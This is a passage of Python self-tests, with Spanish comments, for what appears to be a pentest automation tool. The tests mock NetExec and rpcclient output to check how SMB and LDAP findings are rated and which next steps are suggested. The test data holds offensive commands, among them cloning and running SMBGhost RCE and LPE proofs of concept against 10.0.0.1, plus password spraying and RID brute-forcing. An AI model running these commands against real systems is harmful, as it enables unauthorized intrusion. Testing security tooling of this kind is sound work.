    # siguiente bloque de test, que reproduce el bug real reportado con quick_wins() de verdad).
    _ghost_t = next(t for s, t in _vres["findings"] if s == "critica" and "SMBGhost" in t)
    assert len(_vres.get("_cmd_for", {}).get(_ghost_t, [])) == 3, _vres.get("_cmd_for")

    # Regresión REAL (operador real: build 20348 = Server 2022 dio el mismo aviso de nxc, pero el
    # PoC real de RCE falló limpio con "physical read primitive failed" — el check de nxc/el
    # scanner de ly4k solo confirma dialecto 3.1.1 + compresión, NO el código vulnerable sin
    # parchear, y CVE-2020-0796 SOLO afectó a los builds 18362/18363). Con el build detectado
    # (smb-os-discovery, vía _detect_win_build) FUERA de ese rango, la severidad baja a 'media' y
    # el texto avisa explícitamente en vez de dar un CVSS 10.0 por sentado.
    globals()["nxc_bin"], globals()["run_capture"] = (lambda: "FAKE_NXC"), _fake_vuln_rc
    try:
        _vres_patched = fp_smb("10.0.0.1", [{"port": 445}], [{"port": 445, "name": "smb", "scripts": {}}],
                               {"smb-os-discovery": "OS: Windows Server 2022 Standard 20348"}, False)
    finally:
        globals()["nxc_bin"], globals()["run_capture"] = _real_nxcbin_v, _real_rc_v
    assert not any(s == "critica" and "SMBGhost" in t for s, t in _vres_patched["findings"]), _vres_patched["findings"]
    assert any(s == "media" and "CVE-2020-0796" in t and "20348" in t
               and "FUERA del único rango realmente vulnerable" in t
               for s, t in _vres_patched["findings"]), _vres_patched["findings"]
    # los next-steps (confirmar + los 2 PoC) se siguen dando igual, aunque la severidad baje —
    # el operador puede querer verificarlo de todos modos, el texto ya deja clara la duda.
    assert any("SMBGhost/scanner.py" in n for n in _vres_patched["next"]), _vres_patched["next"]

    # Regresión (operador real, en vivo): el quick win de SMBGhost enseñaba un 'nxc smb ... --users
    # --groups --pass-pol --rid-brute' SIN relación, porque el CVE del hallazgo no aparecía en el
    # texto de su propio next-step (ly4k/SMBGhost no lo menciona) — _cmds_for caía al heurístico
    # genérico de "primeros N del footprint" en vez de usar el comando vinculado. Con _attach_cmd,
    # quick_wins() debe devolver EXACTAMENTE los 3 comandos de SMBGhost, nunca el de rid-brute
    # aunque esté ANTES en next (misma posición que en el informe real que lo reportó).
    _scanner_cmd = "git clone https://github.com/ly4k/SMBGhost && python3 SMBGhost/scanner.py 10.0.0.1   # confirma antes de explotar"
    _rce_cmd = "git clone https://github.com/chompie1337/SMBGhost_RCE_Poc && cd SMBGhost_RCE_Poc && python3 exploit.py -ip 10.0.0.1"
    _lpe_cmd = "git clone https://github.com/danigargu/CVE-2020-0796"
    _unrelated_cmd = "nxc smb 10.0.0.1 -u USER -p PASS --users --groups --pass-pol --rid-brute   # enum AD con credenciales"
    _gh_fp = {"proto": "smb", "title": "SMB", "ports": [445], "steps": [],
              "findings": [("critica", _ghost_t)],
              "next": [_scanner_cmd, _unrelated_cmd, _rce_cmd, _lpe_cmd],   # orden real: el genérico ANTES de los 2 últimos
              "missing": [], "_cmd_for": {_ghost_t: [_scanner_cmd, _rce_cmd, _lpe_cmd]}}
    _gh_wins = quick_wins([_gh_fp])
    _gh_win = next(w for w in _gh_wins if w["title"] == _ghost_t)
    assert _gh_win["cmds"] == [_scanner_cmd, _rce_cmd, _lpe_cmd], _gh_win["cmds"]
    assert _gh_win["targeted"] is True, _gh_win

    # #24: 'INFECTED with DoublePulsar' dentro de un TRACEBACK de nxc (bug upstream: key.decode()
    # sobre un int) NO debe marcar 'YA INFECTADO' — es un crash, no una detección real. EternalBlue
    # (VULNERABLE, impreso antes del crash) sí se mantiene.
    def _fake_dp_crash_rc(cmd, timeout=None, **kw):
        if "-M" in cmd and "ms17-010" in cmd:
            return 0, ("SMB 10.0.0.1 445 WIN7 [*] 10.0.0.1 is likely VULNERABLE to MS17-010! (Windows 7)\n"
                       "Traceback (most recent call last):\n"
                       "  File nxc/modules/ms17-010.py, line 90, in on_admin_login\n"
                       "AttributeError: 'int' object has no attribute 'decode' - INFECTED with DoublePulsar!")
        return 0, "SMB 10.0.0.1 445 DC01 [*] Windows 10 (name:DC01) (domain:X) (signing:True) (SMBv1:None)"
    globals()["nxc_bin"], globals()["run_capture"] = (lambda: "FAKE_NXC"), _fake_dp_crash_rc
    try:
        _dpres = fp_smb("10.0.0.1", [{"port": 445}], [{"port": 445, "name": "smb", "scripts": {}}], {}, False)
    finally:
        globals()["nxc_bin"], globals()["run_capture"] = _real_nxcbin_v, _real_rc_v
    assert any(s == "critica" and "EternalBlue" in t for s, t in _dpres["findings"]), _dpres["findings"]
    assert not any("DoublePulsar" in t for _s, t in _dpres["findings"]), _dpres["findings"]

    # Host NO vulnerable a ninguno de los tres → ningún hallazgo falso positivo.
    def _fake_novuln_rc(cmd, timeout=None, **kw):
        if "-M" in cmd and "ms17-010" in cmd:
            return 0, "SMB 10.0.0.1 445 DC01 [-] 10.0.0.1 does NOT appear vulnerable"
        if "-M" in cmd and ("smbghost" in cmd or "webdav" in cmd):
            return 0, "SMB 10.0.0.1 445 DC01 [*] Windows 10 (name:DC01) (domain:X) (signing:True) (SMBv1:None)"
        return 0, "SMB 10.0.0.1 445 DC01 [*] Windows 10 (name:DC01) (domain:X) (signing:True) (SMBv1:None)"
    globals()["nxc_bin"], globals()["run_capture"] = (lambda: "FAKE_NXC"), _fake_novuln_rc
    try:
        _novres = fp_smb("10.0.0.1", [{"port": 445}], [{"port": 445, "name": "smb", "scripts": {}}], {}, False)
        # #34: con smb-os-discovery (host-script) se reporta la build de Windows como info.
        _wbres = fp_smb("10.0.0.1", [{"port": 445}], [{"port": 445, "name": "smb", "scripts": {}}],
                        {"smb-os-discovery": "OS: Windows Server 2019 Standard 17763"}, False)
    finally:
        globals()["nxc_bin"], globals()["run_capture"] = _real_nxcbin_v, _real_rc_v
    assert not any("EternalBlue" in t or "SMBGhost" in t or "WebClient" in t for _s, t in _novres["findings"])
    assert any(s == "info" and "Windows build 17763" in t for s, t in _wbres["findings"]), _wbres["findings"]

    # _is_samba / Samba detectado → ms17-010/SMBGhost/webdav NUNCA se lanzan (operator-reported,
    # escaneo real contra un Debian con Samba: "ha tirado webdav y cosas de windows... sabiendo al
    # 100 por 100 que es un debian?") — los tres son bugs/servicios exclusivos del código fuente
    # real de Windows (srv.sys/srv2.sys/WebClient), que Samba ni comparte ni implementa, así que
    # lanzarlos contra un 'Samba smbd' confirmado por nmap solo desperdicia tiempo. Se mockea
    # run_capture para FALLAR el test si de verdad se llama con -M ms17-010/smbghost/webdav.
    assert _is_samba([{"port": 445, "product": "Samba smbd 4"}]) is True
    assert _is_samba([{"port": 445, "product": "Microsoft Windows 10 microsoft-ds"}]) is False
    assert _is_samba([{"port": 445}]) is False   # sin 'product' (igual que el resto de selftest): no revienta

    def _fail_if_windows_only_module(cmd, timeout=None, **kw):
        if "-M" in cmd and any(m in cmd for m in ("ms17-010", "smbghost", "webdav")):
            raise AssertionError(f"ms17-010/smbghost/webdav NUNCA deben lanzarse contra Samba: {cmd}")
        return 0, ""
    globals()["nxc_bin"], globals()["run_capture"] = (lambda: "FAKE_NXC"), _fail_if_windows_only_module
    try:
        _sambares = fp_smb("10.0.0.1", [{"port": 445, "product": "Samba smbd 4"}],
                           [{"port": 445, "product": "Samba smbd 4", "name": "smb", "scripts": {}}], {}, False)
    finally:
        globals()["nxc_bin"], globals()["run_capture"] = _real_nxcbin_v, _real_rc_v
    assert any(s == "info" and "Samba detectado" in t for s, t in _sambares["findings"]), _sambares["findings"]

    # BUG real (operador, run en vivo: "porque me da esto si ya lo ha hecho el"): cuando
    # 'enumdomusers' por sesión nula YA devuelve los usuarios (van al hallazgo), el next-step de
    # RID cycling manual era redundante — proponía rehacer a mano exactamente lo que ya se acababa
    # de hacer solo. Solo debe aparecer cuando 'enumdomusers' NO da nada (el cycling manual sí
    # aporta algo ahí). have()=False para smbclient (aísla el path al rpcclient compuesto).
    _real_have_rid, _real_rc_rid, _real_nxcbin_rid = have, run_capture, nxc_bin
    globals()["have"] = lambda name: name == "rpcclient"
    globals()["nxc_bin"] = lambda: None

    def _fake_rpc_users(cmd, timeout=None, **kw):
        return 0, "user:[ken] rid:[0x3e8]\nuser:[takeshi] rid:[0x3e9]\n"
    globals()["run_capture"] = _fake_rpc_users
    try:
        _ridres_found = fp_smb("10.0.0.1", [{"port": 445}], [{"port": 445, "name": "smb", "scripts": {}}], {}, False)
    finally:
        globals()["have"], globals()["run_capture"], globals()["nxc_bin"] = _real_have_rid, _real_rc_rid, _real_nxcbin_rid
    assert any("Usuarios por RPC null-session: ken, takeshi" in t for _s, t in _ridres_found["findings"])
    assert not any("queryuser <RID>" in n for n in _ridres_found["next"]), _ridres_found["next"]

    globals()["have"] = lambda name: name == "rpcclient"
    globals()["nxc_bin"] = lambda: None
    globals()["run_capture"] = lambda cmd, timeout=None, **kw: (0, "srvinfo ok, pero enumdomusers sin usuarios\n")
    try:
        _ridres_empty = fp_smb("10.0.0.1", [{"port": 445}], [{"port": 445, "name": "smb", "scripts": {}}], {}, False)
    finally:
        globals()["have"], globals()["run_capture"], globals()["nxc_bin"] = _real_have_rid, _real_rc_rid, _real_nxcbin_rid
    assert not any("Usuarios por RPC null-session" in t for _s, t in _ridres_empty["findings"])
    assert any("queryuser <RID>" in n for n in _ridres_empty["next"]), _ridres_empty["next"]
    # Mismo enumdomusers vacío pero CON nxc disponible: el cycling manual NO debe salir — nxc
    # --rid-brute ya cubre la enum de RIDs (operador, run real HTB Authority). nxc_bin devuelve una
    # ruta y run_capture responde sin usuarios ni shares (el camino nxc no añade ruido extra aquí).
    globals()["have"] = lambda name: name in ("rpcclient", "nxc")
    globals()["nxc_bin"] = lambda: "/usr/bin/nxc"
    globals()["run_capture"] = lambda cmd, timeout=None, **kw: (0, "srvinfo ok, pero enumdomusers sin usuarios\n")
    try:
        _ridres_nxc = fp_smb("10.0.0.1", [{"port": 445}], [{"port": 445, "name": "smb", "scripts": {}}], {}, False)
    finally:
        globals()["have"], globals()["run_capture"], globals()["nxc_bin"] = _real_have_rid, _real_rc_rid, _real_nxcbin_rid
    assert not any("queryuser <RID>" in n for n in _ridres_nxc["next"]), _ridres_nxc["next"]

    # SMB: login válido vía guest (contraseña vacía) — el next-step NO debe repetir --shares (ya
    # se acaba de lanzar con esta misma identidad, dos líneas más arriba en fp_smb) ni, si es un
    # DC, --users/--rid-brute (los lanza sola _smb_ad_enum más abajo con esta misma identidad) —
    # operador: "esto es comando redundante" sobre un hallazgo real sacado de un HTB box.
    def _fake_guestlogin_rc(cmd, timeout=None, **kw):
        if cmd[0] == "rpcclient":
            return 1, ""
        u = cmd[cmd.index("-u") + 1] if "-u" in cmd else ""
        if "--shares" in cmd and u == "guest":
            return 0, "SMB 10.0.0.1 445 WIN [*] Windows 10 (name:WIN) (domain:WIN) (signing:False) (SMBv1:None)\n" \
                      "SMB 10.0.0.1 445 WIN [+] WIN\\guest: (Guest)"
        if "--shares" in cmd:
            return 1, f"SMB 10.0.0.1 445 WIN [-] WIN\\{u}: STATUS_LOGON_FAILURE"
        return 0, ""   # --rid-brute/--users/--pass-pol de _smb_ad_enum (camino DC): sin datos
    _real_nxcbin_gl, _real_rc_gl = nxc_bin, run_capture
    globals()["nxc_bin"] = lambda: "FAKE_NXC"
    globals()["run_capture"] = _fake_guestlogin_rc
    try:
        # no-DC: ni Kerberos(88)/ADWS(9389) ni LDAP(389/3268)+SMB — _smb_ad_enum nunca corre.
        _glres_nodc = fp_smb("10.0.0.1", [{"port": 445}], [{"port": 445, "name": "smb", "scripts": {}}], {}, False)
    finally:
        globals()["nxc_bin"], globals()["run_capture"] = _real_nxcbin_gl, _real_rc_gl
    assert any(s == "alta" and "login válido vía invitado" in t for s, t in _glres_nodc["findings"]), _glres_nodc["findings"]
    assert any("--users --rid-brute" in n and "--shares" not in n for n in _glres_nodc["next"]), _glres_nodc["next"]
    globals()["nxc_bin"] = lambda: "FAKE_NXC"
    globals()["run_capture"] = _fake_guestlogin_rc
    try:
        # DC (puerto 88 Kerberos): _smb_ad_enum sí corre con esta misma identidad más abajo —
        # el next-step manual de aquí sería puro ruido duplicado.
        _glres_dc = fp_smb("10.0.0.1", [{"port": 445}, {"port": 88}],
                           [{"port": 445, "name": "smb", "scripts": {}}, {"port": 88, "name": "kerberos-sec", "scripts": {}}],
                           {}, False)
    finally:
        globals()["nxc_bin"], globals()["run_capture"] = _real_nxcbin_gl, _real_rc_gl
    assert any(s == "alta" and "login válido vía invitado" in t for s, t in _glres_dc["findings"]), _glres_dc["findings"]
    assert not any("--shares --users --rid-brute" in n for n in _glres_dc["next"]), _glres_dc["next"]
    assert not any(("--users --rid-brute" in n or "--rid-brute --users" in n) and "nxc smb 10.0.0.1 -u guest" in n
                   for n in _glres_dc["next"]), _glres_dc["next"]

    # _detect_samba_version / _downgrade_old_samba_exploits (operador, mismo run: 62 exploits de
    # exploit-db "critica" contra un Debian con Samba 4.13.13 real, casi todos de Samba 1.x/2.x/3.x
    # de hace 20 años — nmap -sV solo da el major ('Samba smbd' versión '4'), pero la versión
    # PRECISA ya queda en el comentario del share IPC$ que nxc/smbclient imprimen al listar shares
    # — formato real confirmado en un commands.log real: 'IPC Service (Samba 4.13.13-Debian)').
    _samba_fp = [{"proto": "smb", "steps": [
        {"cmd": "nxc smb ... --shares", "ok": True,
         "output": "SMB  10.0.0.1  445  X  IPC$   IPC Service (Samba 4.13.13-Debian)", "note": ""}]}]
    assert _detect_samba_version(_samba_fp) == (4, 13, 13)
    assert _detect_samba_version([{"proto": "smb", "steps": [{"cmd": "x", "ok": True, "output": "", "note": ""}]}]) is None
    assert _detect_samba_version([]) is None   # sin footprint SMB: no revienta

    _samba_vulns = [
        {"product": "Samba smbd", "exploits": [
            {"title": "Samba 2.2.8 - Brute Force Method Remote Command Execution", "sev": "critica"},
            {"title": "Samba 3.0.20 < 3.0.25rc3 - 'Username' map script' Command Execution", "sev": "critica"},
            {"title": "Samba - generic RCE sin versión en el título", "sev": "alta"},  # sin versión: NUNCA se rebaja
        ]},
        {"product": "Apache httpd", "exploits": [
            {"title": "Apache 2.4.49 - Path Traversal", "sev": "critica"},  # producto NO samba: intacto
        ]},
    ]
    _downgrade_old_samba_exploits(_samba_vulns, (4, 13, 13))
    _smb_ex = _samba_vulns[0]["exploits"]
    assert _smb_ex[0]["sev"] == "baja" and "Samba 4.13.13" in _smb_ex[0]["title"]
    assert _smb_ex[1]["sev"] == "baja" and "probablemente no aplica" in _smb_ex[1]["title"]
    assert _smb_ex[2]["sev"] == "alta"   # sin versión reconocible: conservador, se deja tal cual
    assert _samba_vulns[1]["exploits"][0]["sev"] == "critica"   # Apache: no es 'samba', intacto
    # Mismo major (o posterior) que el real: NUNCA se rebaja, aunque haya versión en el título.
    _same_major = [{"product": "Samba smbd", "exploits": [{"title": "Samba 4.5.0 - algo", "sev": "alta"}]}]
    _downgrade_old_samba_exploits(_same_major, (4, 13, 13))
    assert _same_major[0]["exploits"][0]["sev"] == "alta"
    _downgrade_old_samba_exploits(_samba_vulns, None)   # sin versión conocida: no toca nada (ya rebajado arriba, re-chequeo no rompe)
    assert _smb_ex[0]["sev"] == "baja"

    # _downgrade_wrong_product_exploits (operador, mismo run real): buscar 'Samba 4' también casa
    # con 'Sambar Server' — producto DISTINTO y sin relación (confirmado: EDB-19761/20223/20570/…,
    # todas tituladas 'Sambar Server ...') — se cuela como 'alta' incluso DESPUÉS de limpiar las
    # versiones antiguas, porque 'Sambar Server 4.1 Beta' tiene el MISMO major (4) que el real.
    # No hace falta versión conocida para esto: r'\bSamba\b' nunca casa con 'Sambar' (la 'r' rompe
    # el límite de palabra).
    _wp_vulns = [
        {"product": "Samba smbd", "exploits": [
            {"title": "Samba 4.5.2 - Symlink Race Permits Opening Files Outside Share Directory", "sev": "alta"},
            {"title": "Sambar Server 4.1 Beta - Admin Access", "sev": "alta"},
            {"title": "Sambar Server 5.x - Information Disclosure", "sev": "alta"},
        ]},
        {"product": "Apache httpd", "exploits": [
            {"title": "Apache 2.4.49 - Path Traversal", "sev": "critica"},  # producto NO samba: intacto
        ]},
    ]
    _downgrade_wrong_product_exploits(_wp_vulns, "Samba")
    _wp_ex = _wp_vulns[0]["exploits"]
    assert _wp_ex[0]["sev"] == "alta"   # 'Samba' SÍ aparece como palabra suelta: no se toca
    assert _wp_ex[1]["sev"] == "baja" and "cruce de nombres" in _wp_ex[1]["title"]
    assert _wp_ex[2]["sev"] == "baja" and "cruce de nombres" in _wp_ex[2]["title"]
    assert _wp_vulns[1]["exploits"][0]["sev"] == "critica"   # Apache: no es 'samba', intacto

    # ── Resultados parciales por timeout presentados como completos (complaint #2) ───────────────
    # #23: la sonda de Zerologon de fp_smb usa _run_capture_retry — una PRIMERA salida vacía (blip
    # del túnel, caso real documentado en el propio código) se REINTENTA antes de leerse como "no
    # vulnerable". Sin el fix (run_capture a secas) el crítico se perdía en silencio. Se aísla el
    # path mockeando _smb_ad_enum (que iría por Popen directo con el binario falso).
    _zl_calls = {"n": 0}
    def _fake_zl_rc(cmd, timeout=None, **kw):
        if "-M" in cmd and "zerologon" in cmd:
            _zl_calls["n"] += 1
            return (None, "") if _zl_calls["n"] == 1 else (0, "ZEROLOGON 10.0.0.1 445 DC01 VULNERABLE")
        return 0, "SMB 10.0.0.1 445 DC01 [*] Windows Server 2019 (name:DC01) (domain:corp.local) (signing:True) (SMBv1:None)"
    _real_ade = _smb_ad_enum
    globals()["nxc_bin"], globals()["run_capture"], globals()["_smb_ad_enum"] = (lambda: "FAKE_NXC"), _fake_zl_rc, (lambda *a, **k: None)
    try:
        _zlres = fp_smb("10.0.0.1", [{"port": 445}],
                        [{"port": 445, "name": "smb", "scripts": {}}, {"port": 88, "name": "kerberos", "scripts": {}}], {}, False)
    finally:
        globals()["nxc_bin"], globals()["run_capture"], globals()["_smb_ad_enum"] = _real_nxcbin_v, _real_rc_v, _real_ade
    assert _zl_calls["n"] >= 2, f"zerologon no reintentó tras salida vacía: {_zl_calls}"
    assert any(s == "critica" and "Zerologon" in t for s, t in _zlres["findings"]), _zlres["findings"]

    # #47: una consulta de enum de BD cortada por timeout (rc=None, texto de error como salida) NO
    # se parsea como "bases de datos" — antes cada línea de error contaba como una BD.
    _real_have_db, _real_rc_db = globals()["have"], run_capture
    globals()["have"] = lambda *_a, **_k: True
    globals()["run_capture"] = lambda *a, **k: (None, "ERROR 2013 (HY000): Lost connection to MySQL server during query")
    try:
        assert _db_enum_mysql(_fp("mysql", "MySQL", [3306]), "1.2.3.4", 3306, "root", "x") == ([], {})
        assert _db_enum_postgres(_fp("postgres", "PostgreSQL", [5432]), "1.2.3.4", 5432, "postgres", "x") == ([], {})
    finally:
        globals()["have"], globals()["run_capture"] = _real_have_db, _real_rc_db

    # #56: un spray en bloque cortado por timeout (rc=None) añade un aviso 'INCOMPLETO' — 0 hits NO
    # se lee como "sin credenciales".
    _real_rc_bk = run_capture
    globals()["run_capture"] = lambda cmd, timeout=None, **kw: (None, "")
    try:
        _bk = _fp("smb", "SMB", [445])
        _bk_hits = _nxc_bulk(_bk, "smb", "1.2.3.4", 445, 445, ["u1", "u2"], ["p1", "p2"], False, "FAKE_NXC", False, False)
    finally:
        globals()["run_capture"] = _real_rc_bk
    assert _bk_hits == [] and any("INCOMPLETO" in t for _s, t in _bk["findings"]), _bk["findings"]

    # TEMA 7 (NetExec): un spray en bloque rechazado por NTLM restringido/deshabilitado en el DC
    # (STATUS_NOT_SUPPORTED, GPO 'Restrict NTLM') no debe leerse como "0 combinaciones válidas" —
    # antes pasaba en SILENCIO, indistinguible de un spray limpio sin resultados. Se informa y se
    # deja el comando MANUAL con '-k' (nunca se reintenta solo: doblaría los intentos sin que el
    # operador lo decida).
    _real_rc_bkntlm = run_capture
    globals()["run_capture"] = lambda cmd, timeout=None, **kw: (0, (
        "SMB  1.2.3.4  445  DC  [-] voleur.htb\\u1:p1 STATUS_NOT_SUPPORTED (The request is not supported.)\n"
        "SMB  1.2.3.4  445  DC  [-] voleur.htb\\u1:p2 STATUS_NOT_SUPPORTED (The request is not supported.)\n"))
    try:
        _bkn = _fp("smb", "SMB", [445])
        _bkn_hits = _nxc_bulk(_bkn, "smb", "1.2.3.4", 445, 445, ["u1"], ["p1", "p2"], False, "FAKE_NXC", False, False,
                              domain="voleur.htb")
    finally:
        globals()["run_capture"] = _real_rc_bkntlm
    assert _bkn_hits == [], _bkn_hits
    assert any(s == "media" and "STATUS_NOT_SUPPORTED" in t and "NTLM restringido" in t for s, t in _bkn["findings"]), _bkn["findings"]
    assert any("-k" in n and "users.txt" in n for n in _bkn["next"]), _bkn["next"]
    # con --local-auth (cuenta LOCAL, sin dominio/Kerberos de por medio): el mismo texto de salida
    # NO debe generar este hallazgo (_ntlm_restricted_indeterminate lo filtra el llamante).
    globals()["run_capture"] = lambda cmd, timeout=None, **kw: (0, (
        "SMB  1.2.3.4  445  DC  [-] u1:p1 STATUS_NOT_SUPPORTED (The request is not supported.)\n"))
    try:
        _bkn2 = _fp("smb", "SMB", [445])
        _nxc_bulk(_bkn2, "smb", "1.2.3.4", 445, 445, ["u1"], ["p1"], False, "FAKE_NXC", False, True)
    finally:
        globals()["run_capture"] = _real_rc_bkntlm
    assert not any("NTLM restringido" in t for _s, t in _bkn2["findings"]), _bkn2["findings"]

    # #33: kerbrute userenum cortado por timeout (rc=None, salida parcial) marca el hallazgo como
    # '(PARCIAL …)' en vez de presentar la lista como completa.
    _real_kb_b, _real_kb_wl, _real_kb_to = _kerbrute_bin, _userenum_wordlist, _kerbrute_timeout
    _real_kb_rc, _real_no_ue = run_capture, NO_USERENUM
    globals()["_kerbrute_bin"] = lambda: "FAKE_KB"
    globals()["_userenum_wordlist"] = lambda *_a, **_k: "/tmp/fake_wl.txt"
    globals()["_kerbrute_timeout"] = lambda *_a, **_k: 30
    globals()["NO_USERENUM"] = False
    globals()["run_capture"] = lambda cmd, timeout=None, **kw: (None, "[+] VALID USERNAME:\t jsmith@corp.local")
    try:
        _kbp = _fp("kerberos", "Kerberos", [88])
        _kerbrute_userenum(_kbp, "1.2.3.4", "corp.local", None)
    finally:
        globals()["_kerbrute_bin"], globals()["_userenum_wordlist"], globals()["_kerbrute_timeout"] = _real_kb_b, _real_kb_wl, _real_kb_to
        globals()["run_capture"], globals()["NO_USERENUM"] = _real_kb_rc, _real_no_ue
    assert any("PARCIAL" in t for _s, t in _kbp["findings"]), _kbp["findings"]

    # _parse_nxc_ldap_signing / _parse_nxc_ldap_cbt: banner de nxc ldap, formato real
    # confirmado contra el código fuente de nxc (print_host_info de nxc/protocols/ldap.py) —
    # el módulo '-M ldap-checker' que hacía esto está retirado ('[REMOVED]' en su propio
    # código fuente), ahora sale solo con conectar, SIN módulo.
    assert _parse_nxc_ldap_signing(
        "LDAP 10.0.0.1 389 DC01 [*] Windows Server 2022 (name:DC01) (domain:X) (signing:Enforced) (channel binding:Always)") is True
    assert _parse_nxc_ldap_signing(
        "LDAP 10.0.0.1 389 DC01 [*] Windows Server 2022 (name:DC01) (domain:X) (signing:None) (channel binding:Never)") is False
    assert _parse_nxc_ldap_signing(
        "LDAP 10.0.0.1 389 DC01 [*] Windows Server 2022 (name:DC01) (domain:X) (signing:Unknown) (channel binding:Never)") is None
    assert _parse_nxc_ldap_signing("") is None
    assert _parse_nxc_ldap_cbt(
        "LDAP 10.0.0.1 389 DC01 [*] ... (signing:None) (channel binding:When Supported)") == "When Supported"
    assert _parse_nxc_ldap_cbt("") is None

    # nxc_auth(proto='ldap'): signing NO requerido → hallazgo 'media' + metadata interna
    # '_ldap_signing_disabled' (mismo patrón que '_signing_disabled' de SMB arriba). UN SOLO
    # hallazgo aunque se prueben varias identidades (null/guest/Administrator) — no uno
    # repetido por cada una, y el banner sale aunque NINGÚN login llegue a entrar.
    _real_la_rc = run_capture

    def _fake_la_rc(cmd, timeout=None, **kw):
        return 0, ("LDAP 10.0.0.1 389 DC01 [*] Windows Server 2022 (name:DC01) (domain:X) "
                   "(signing:None) (channel binding:Never)")
    globals()["run_capture"] = _fake_la_rc
    try:
        _lares = _fp("ldap", "LDAP", [389])
        _la_auth = nxc_auth("FAKE_NXC", "ldap", "10.0.0.1", _lares)
    finally:
        globals()["run_capture"] = _real_la_rc
    assert _la_auth is None   # ningún '[+]' en el fake → ningún login válido; el signing se lee igual
    _ldap_sign_findings = [t for s, t in _lares["findings"] if "LDAP: signing NO requerido" in t]
    assert len(_ldap_sign_findings) == 1   # UNA sola vez, no una por cada identidad null/guest/Administrator
    assert "ESC8" in _ldap_sign_findings[0] and "channel binding: Never" in _ldap_sign_findings[0]
    assert _lares["_ldap_signing_disabled"] is True

    # Con signing:Enforced, nada de esto aparece.
    def _fake_la_rc_enforced(cmd, timeout=None, **kw):
        return 0, ("LDAP 10.0.0.1 389 DC01 [*] Windows Server 2022 (name:DC01) (domain:X) "
                   "(signing:Enforced) (channel binding:Always)")
    globals()["run_capture"] = _fake_la_rc_enforced
    try:
        _lares2 = _fp("ldap", "LDAP", [389])
        nxc_auth("FAKE_NXC", "ldap", "10.0.0.1", _lares2)
    finally:
        globals()["run_capture"] = _real_la_rc
    assert not any("signing NO requerido" in t for _s, t in _lares2["findings"])
    assert "_ldap_signing_disabled" not in _lares2

    # signing:Enforced pero channel binding:Never — el relay sigue siendo viable contra LDAPS
    # aunque LDAP (en claro) esté protegido; antes este caso no se informaba (solo se miraba
    # 'signing is False').
    def _fake_la_rc_cbt_never(cmd, timeout=None, **kw):
        return 0, ("LDAP 10.0.0.1 389 DC01 [*] Windows Server 2022 (name:DC01) (domain:X) "
                   "(signing:Enforced) (channel binding:Never)")
    globals()["run_capture"] = _fake_la_rc_cbt_never
    try:
        _lares3 = _fp("ldap", "LDAP", [389])
        nxc_auth("FAKE_NXC", "ldap", "10.0.0.1", _lares3)
    finally:
        globals()["run_capture"] = _real_la_rc
    assert any(s == "media" and "channel binding en 'Never'" in t for s, t in _lares3["findings"]), _lares3["findings"]
    assert not any("signing NO requerido" in t for _s, t in _lares3["findings"])   # LDAP signing SÍ forzado

    # NTLM desactivado (HTB Voleur): el banner enseña los valores INICIALES de nxc
    # ('signing:None', 'channel binding:Never') porque no pudo medirlos → ni "NO requerido" ni
    # "Never": un único "NO comprobable".
    def _fake_la_rc_nontlm(cmd, timeout=None, **kw):
        return 0, ("LDAP 10.0.0.1 389 DC [*] None (name:DC) (domain:voleur.htb) "
                   "(signing:None) (channel binding:Never) (NTLM:False)\n"
                   "LDAP 10.0.0.1 389 DC [-] voleur.htb\\: STATUS_NOT_SUPPORTED")
    globals()["run_capture"] = _fake_la_rc_nontlm
    try:
        _lares_nt = _fp("ldap", "LDAP", [389])
        nxc_auth("FAKE_NXC", "ldap", "10.0.0.1", _lares_nt)
    finally:
        globals()["run_capture"] = _real_la_rc
    assert sum("NO comprobable (NTLM desactivado" in t for _s, t in _lares_nt["findings"]) == 1, _lares_nt["findings"]
    assert not any("signing NO requerido" in t or "channel binding en 'Never'" in t
                   for _s, t in _lares_nt["findings"]), _lares_nt["findings"]
    assert "_ldap_signing_disabled" not in _lares_nt

    # Ni 'signing:' ni 'channel binding:' en el banner (versión de nxc que no los imprime, o
    # parseo fallido) → "NO comprobado", nunca silencio total (que se lee como "sin problema").
    def _fake_la_rc_unknown(cmd, timeout=None, **kw):
        return 0, "LDAP 10.0.0.1 389 DC01 [*] Windows Server 2022 (name:DC01) (domain:X)"
    globals()["run_capture"] = _fake_la_rc_unknown
    try:
        _lares4 = _fp("ldap", "LDAP", [389])
        nxc_auth("FAKE_NXC", "ldap", "10.0.0.1", _lares4)
    finally:
        globals()["run_capture"] = _real_la_rc
    assert any(s == "info" and "NO comprobado" in t for s, t in _lares4["findings"]), _lares4["findings"]

    # nxc_auth: una sesión válida anónima (null/guest) por WMI o LDAP es 'media' (bajo valor),
    # no 'alta' — pedido en vivo ("WMI null es más media que alta"). Por SMB sí es 'alta'.
    def _fake_anon_ok(cmd, timeout=None, **kw):
        return 0, "PROTO 10.0.0.1 135 DC01 [+] inlanefreight\\:"   # null session válida ('[+]' sin Pwn3d)
    globals()["run_capture"] = _fake_anon_ok
    try:
        _wmi_anon = _fp("wmi", "WMI", [135]); nxc_auth("FAKE_NXC", "wmi", "10.0.0.1", _wmi_anon)
        _smb_anon = _fp("smb", "SMB", [445]); nxc_auth("FAKE_NXC", "smb", "10.0.0.1", _smb_anon)
    finally:
        globals()["run_capture"] = _real_la_rc
    assert any(s == "media" and "sesión válida vía sesión nula" in t for s, t in _wmi_anon["findings"]), _wmi_anon["findings"]
    assert not any(s == "alta" and "sesión válida" in t for s, t in _wmi_anon["findings"])
    assert any(s == "alta" and "sesión válida vía sesión nula" in t for s, t in _smb_anon["findings"]), _smb_anon["findings"]

    # fp_msrpc: guarda '_coerce'/'_coerce_via' como metadata interna (consumida por
    # footprint_services) además de los findings de PrinterBug/PetitPotam que ya emitía.
    assert _mres["_coerce"] is True and "MS-RPRN" in _mres["_coerce_via"]    # _mres: fixture existente arriba (spooler+EFSR)
    assert _mres2["_coerce"] is True and _mres2["_coerce_via"] == "MS-EFSR"  # _mres2: fixture existente, solo EFSR
    _real_nxcbin_mc, _real_rpcdumpbin_mc, _real_rc_mc = nxc_bin, globals()["_rpcdump_bin"], run_capture
    globals()["nxc_bin"], globals()["_rpcdump_bin"] = (lambda: None), (lambda: "FAKE_RPCDUMP")
    globals()["run_capture"] = lambda cmd, timeout=None, **kw: (0, "Protocol: [MS-SCMR]: nada de coacción aquí")
    try:
        _mres3 = fp_msrpc("10.0.0.1", _msvc, _msvc, {}, False)
    finally:
        globals()["nxc_bin"], globals()["_rpcdump_bin"], globals()["run_capture"] = \
            _real_nxcbin_mc, _real_rpcdumpbin_mc, _real_rc_mc
